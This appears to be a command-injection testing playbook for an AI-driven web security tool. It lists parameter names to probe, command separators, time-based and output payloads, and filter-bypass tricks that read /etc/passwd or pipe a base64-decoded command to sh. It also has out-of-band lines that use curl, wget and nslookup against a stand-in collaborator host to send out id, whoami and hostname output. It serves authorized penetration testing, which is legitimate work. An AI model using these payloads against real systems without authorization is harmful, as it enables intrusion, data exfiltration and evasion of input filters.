# Command Injection Testing

Test for OS command injection vulnerabilities.

## Identify Injection Points
Use `get_proxy_http_history_regex`:
```
cmd=|exec=|command=|execute=|ping=|traceroute=|nslookup=
host=|ip=|shell=|run=|call=|system=|process=
```

Also check form fields that might be passed to system commands: IP inputs, file operations, system utilities.

## Testing Methodology

### Step 1: Command Separators
Send via `send_http1_request`, test each separator:

| Separator | Example | Platform |
|-----------|---------|----------|
| `;` | `; id` | Unix/Windows |
| `&&` | `&& id` | Unix/Windows |
| `\|\|` | `\|\| id` | Unix/Windows |
| `\|` | `\| id` | Unix (pipe) |
| `\n` | `%0a id` | Unix |
| `\r\n` | `%0d%0a id` | Windows |
| `` ` `` | `` `id` `` | Unix |
| `$()` | `$(id)` | Unix |

### Step 2: Time-Based Detection
When output not visible in response:

| Payload | Platform | Expected |
|---------|----------|----------|
| `; sleep 5` | Unix | 5s delay |
| `\| timeout 5` | Windows | 5s delay |
| `; ping -c 5 127.0.0.1` | Unix | ~4s delay |
| `& ping -n 5 127.0.0.1` | Windows | ~4s delay |

Measure response time — >3s difference from baseline confirms injection.

### Step 3: Output Detection
When output reflected:

| Payload | Expected Output |
|---------|----------------|
| `; whoami` | Username |
| `; id` | UID/GID |
| `; uname -a` | Kernel info |
| `; hostname` | Hostname |
| `; pwd` | Working directory |
| `\| dir` (Win) | Directory listing |
| `; ls -la` | Directory listing |

### Step 4: Blind Injection (OOB)
Use `generate_collaborator_payload`, then:

| Payload | Platform |
|---------|----------|
| `; curl http://COLLAB` | Unix |
| `; wget http://COLLAB` | Unix |
| `; nslookup COLLAB` | Both |
| `\| nslookup COLLAB` | Windows |
| `; ping COLLAB` | Both |

Then `get_collaborator_interactions` to confirm.

### Step 5: Data Exfiltration (Blind)
```bash
; curl http://COLLAB/$(id|base64)
; wget http://COLLAB/$(whoami)
; nslookup $(hostname).COLLAB
```

## Bypass Techniques

### Space Bypass
| Technique | Example |
|-----------|---------|
| `${IFS}` | `cat${IFS}/etc/passwd` |
| `$IFS$9` | `cat$IFS$9/etc/passwd` |
| Tab `%09` | `cat%09/etc/passwd` |
| `{cmd,args}` | `{cat,/etc/passwd}` |
| `<` redirect | `cat</etc/passwd` |

### Keyword Bypass
If `cat`, `id`, etc. are blocked:

| Technique | Example |
|-----------|---------|
| Quotes | `c'a't /etc/passwd` |
| Backslash | `c\a\t /etc/passwd` |
| Variable | `a=c;b=at;$a$b /etc/passwd` |
| Wildcard | `/???/?a? /???/??ss??` |
| Base64 | `echo Y2F0IC9ldGMvcGFzc3dk|base64 -d|sh` |

### Slash Bypass
| Technique | Example |
|-----------|---------|
| `$HOME` | `cat $HOME/../etc/passwd` |
| Tr command | `echo /etc/passwd|tr ' ' '/'` |
| `$PATH` | `${PATH:0:1}` = `/` |

### Blacklisted Character Bypass
- **Quotes blocked**: Use `$()` instead of backticks
- **Semicolons blocked**: Use `%0a` (newline)
- **Ampersand blocked**: Use `||` or pipe `|`

## Response Analysis
- Command output in response → **critical**
- Time delay >3s → confirmed blind injection
- DNS/HTTP interaction on Collaborator → confirmed OOB
- Different error messages for valid/invalid commands → possible injection
